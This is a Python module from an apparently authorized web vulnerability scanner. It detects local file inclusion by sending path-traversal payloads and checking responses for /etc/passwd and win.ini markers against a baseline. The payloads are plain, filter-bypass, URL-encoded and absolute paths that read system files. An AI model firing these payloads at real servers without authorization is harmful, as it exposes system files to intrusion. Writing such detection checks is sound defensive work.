"""Local File Inclusion / Path Traversal detection via file-content markers.

Detection principle: send traversal payloads in parameter values and confirm
ONLY when a well-known operating-system file marker appears in the probe
response while being absent from the baseline:
  - POSIX: /etc/passwd markers ("root:x:", "root:*:")
  - Windows: win.ini markers ("[fonts]", "[extensions]")

Payload families cover plain traversal, filter-bypass variants (doubled
separators, URL encoding, mixed slashes), and absolute paths.

SAFETY & OPERATIONAL GUARANTEES:
- Disabled by default; requires checks.lfi.enabled + authorization.acknowledged.
- READ-ONLY: requests only ever target well-known public proof files
  (/etc/passwd, win.ini). Never requests credential stores, private keys,
  or application data, and never writes anything.
- Tests only parameters present in the target query string or listed in
  checks.lfi.parameters.
- Evidence stores only the parameter, payload family, and matched marker
  NAME (e.g. "etc_passwd_root"). File contents are NEVER stored.
"""

import uuid

from challenger.checks.base import Check, CheckContext, CheckResult, make_error_finding
from challenger.checks.injection_common import (
    build_probe_target,
    get_baseline_response,
    injection_gates,
    iter_probe_points,
    send_probe,
)
from challenger.checks.probe_helpers import (
    get_point_baseline,
    is_root_query_point,
    refute_point,
    slug_for_point,
)
from challenger.models import Confidence, Finding, FindingStatus, Observation, Severity
from challenger.net.transport import NetworkResponse
from challenger.verification.refute import apply_outcome

# (payload_family, payload, target_file, marker_substrings)
_PROBES: list[tuple[str, str, str, tuple[str, ...]]] = [
    ("posix_traversal", "../../../../../../../../etc/passwd", "/etc/passwd", ("root:x:", "root:*:")),
    ("posix_traversal_filter_bypass", "....//....//....//....//etc/passwd", "/etc/passwd", ("root:x:", "root:*:")),
    ("posix_traversal_encoded", "..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd", ("root:x:", "root:*:")),
    ("posix_absolute", "/etc/passwd", "/etc/passwd", ("root:x:", "root:*:")),
    ("windows_traversal", "..\\..\\..\\..\\windows\\win.ini", "win.ini", ("[fonts]", "[extensions]")),
    ("windows_absolute", "C:\\windows\\win.ini", "win.ini", ("[fonts]", "[extensions]")),
]

# Marker-name labels for evidence (never the file content itself).
_MARKER_LABELS = {
    "root:x:": "etc_passwd_root_x",
    "root:*:": "etc_passwd_root_star",
    "[fonts]": "win_ini_fonts_section",
    "[extensions]": "win_ini_extensions_section",
}


class LFICheck(Check):
    """Local File Inclusion confirmation check.

    Kill-chain phase: exploitation_confirmation — returning protected file
    content is proof that the traversal reached the filesystem.
    """

    name: str = "lfi"
    required: bool = False

    def run(self, ctx: CheckContext) -> CheckResult:
        cfg = getattr(ctx.config.checks, "lfi", None)
        gated = injection_gates(ctx, self.name, cfg)
        if gated is not None:
            return gated

        points = iter_probe_points(
            ctx,
            getattr(cfg, "parameters", None),
            include_locations=("query", "json", "form", "multipart", "path"),
        )
        if not points:
            return CheckResult()

        baseline, err = get_baseline_response(ctx, self.name)
        if err is not None:
            return err

        observations: list[Observation] = []
        findings: list[Finding] = []
        baseline_cache: dict[tuple[str, str, str], NetworkResponse] = {}

        for endpoint, location, param in points:
            ep_base, base_exc = get_point_baseline(
                ctx, endpoint, location, param, baseline, baseline_cache
            )
            tag, skey_suffix, target_url = slug_for_point(ctx, endpoint, location, param)
            extra_finding_kwargs: dict = {"target_url": target_url} if target_url else {}
            if ep_base is None:
                err_obs = Observation(
                    id=f"{ctx.run_id}-obs-lfi-{tag}-{uuid.uuid4().hex[:6]}",
                    run_id=ctx.run_id,
                    check=self.name,
                    kind="lfi_probe_error",
                    evidence={
                        "parameter": param,
                        "location": location,
                        "endpoint": endpoint.url,
                        "error": str(base_exc),
                    },
                    timestamp=ctx.current_iso_timestamp,
                )
                observations.append(err_obs)
                findings.append(
                    make_error_finding(
                        ctx,
                        check_name=self.name,
                        reason_code="probe_request_failed",
                        message=f"LFI baseline for {location} parameter '{param}' failed: {base_exc}",
                        observation_ids=[err_obs.id],
                    )
                )
                continue

            baseline_lower = ep_base.body.decode("utf-8", errors="replace").lower()
            hit: tuple[str, str, str] | None = None
            probe_failed = False

            for family, payload, target_file, markers in _PROBES:
                live_markers = [m for m in markers if m.lower() not in baseline_lower]
                if not live_markers:
                    continue

                try:
                    if is_root_query_point(ctx, endpoint, location):
                        probe_resp = ctx.transport.request(
                            "GET", build_probe_target(ctx, param, payload)
                        )
                    else:
                        probe_resp = send_probe(ctx, endpoint, location, param, payload)
                except Exception as exc:
                    err_obs = Observation(
                        id=f"{ctx.run_id}-obs-lfi-{tag}-{uuid.uuid4().hex[:6]}",
                        run_id=ctx.run_id,
                        check=self.name,
                        kind="lfi_probe_error",
                        evidence={
                            "parameter": param,
                            "location": location,
                            "endpoint": endpoint.url,
                            "error": str(exc),
                        },
                        timestamp=ctx.current_iso_timestamp,
                    )
                    observations.append(err_obs)
                    findings.append(
                        make_error_finding(
                            ctx,
                            check_name=self.name,
                            reason_code="probe_request_failed",
                            message=f"LFI probe for {location} parameter '{param}' failed: {exc}",
                            observation_ids=[err_obs.id],
                        )
                    )
                    probe_failed = True
                    break

                probe_text = probe_resp.body.decode("utf-8", errors="replace")
                probe_lower = probe_text.lower()

                for marker in live_markers:
                    if marker.lower() in probe_lower:
                        hit = (family, target_file, _MARKER_LABELS.get(marker, "file_marker"))
                        break
                if hit is not None:
                    break

            if probe_failed and hit is None:
                continue

            obs_id = f"{ctx.run_id}-obs-lfi-{tag}-{uuid.uuid4().hex[:6]}"
            finding_id = f"{ctx.run_id}-find-lfi-{tag}"
            stable_key = f"lfi_{skey_suffix}"

            if hit is not None:
                family, target_file, marker_label = hit
                obs = Observation(
                    id=obs_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    kind="lfi_file_marker_detected",
                    evidence={
                        "parameter": param,
                        "location": location,
                        "endpoint": endpoint.url,
                        "payload_family": family,
                        "target_file": target_file,
                        "marker": marker_label,
                    },
                    timestamp=ctx.current_iso_timestamp,
                )
                observations.append(obs)

                hit_markers = next(m for f, _, _, m in _PROBES if f == hit[0])
                status = FindingStatus.confirmed
                severity = Severity.high
                reason_code = "lfi_file_marker_detected"
                rationale = (
                    f"Path traversal probe in {location} parameter '{param}' (family: {family}) returned "
                    f"content of '{target_file}' (marker: {marker_label}), absent from baseline. "
                    "Read-only proof of local file inclusion; no file contents were stored. (CWE-22)"
                )
                outcome, benign_reproduced = refute_point(
                    ctx,
                    endpoint,
                    location,
                    param,
                    signal_fn=lambda r, hm=hit_markers: any(
                        m.lower() in r.body.decode("utf-8", errors="replace").lower()
                        for m in hm
                    ),
                )
                if benign_reproduced:
                    status = FindingStatus.rejected
                    severity = None
                    reason_code = "lfi_benign_reproduced"
                    rationale = (
                        f"File marker reproduced on benign control input for {location} parameter '{param}'; LFI refuted."
                    )
                elif outcome is not None:
                    obs.evidence["refute_votes"] = [
                        {"name": v.name, "reproduced_signal": v.reproduced_signal, "detail": v.detail}
                        for v in outcome.votes
                    ]
                    status, severity, reason_code, rationale = apply_outcome(
                        status, severity, reason_code, rationale, outcome
                    )

                findings.append(
                    Finding(
                        id=finding_id,
                        run_id=ctx.run_id,
                        check=self.name,
                        status=status,
                        severity=severity,
                        confidence=Confidence.high,
                        rationale=rationale,
                        verification_predicate="known_file_marker_in_response == True",
                        observation_ids=[obs_id],
                        reason_code=reason_code,
                        timestamp=ctx.current_iso_timestamp,
                        rule_id="lfi_file_content_disclosure",
                        target_origin=ctx.target.origin,
                        stable_key=stable_key,
                        **extra_finding_kwargs,
                    )
                )
            else:
                obs = Observation(
                    id=obs_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    kind="lfi_no_file_marker",
                    evidence={
                        "parameter": param,
                        "location": location,
                        "endpoint": endpoint.url,
                    },
                    timestamp=ctx.current_iso_timestamp,
                )
                observations.append(obs)
                findings.append(
                    Finding(
                        id=finding_id,
                        run_id=ctx.run_id,
                        check=self.name,
                        status=FindingStatus.rejected,
                        severity=None,
                        confidence=Confidence.high,
                        rationale=(
                            f"No known file-content markers observed for {location} parameter '{param}' across all "
                            "traversal payload families; this does not show the parameter is safe."
                        ),
                        verification_predicate="known_file_marker_in_response == False",
                        observation_ids=[obs_id],
                        reason_code="no_file_marker_detected",
                        timestamp=ctx.current_iso_timestamp,
                        rule_id="lfi_file_content_disclosure",
                        target_origin=ctx.target.origin,
                        stable_key=stable_key,
                        **extra_finding_kwargs,
                    )
                )

        return CheckResult(observations=observations, findings=findings)
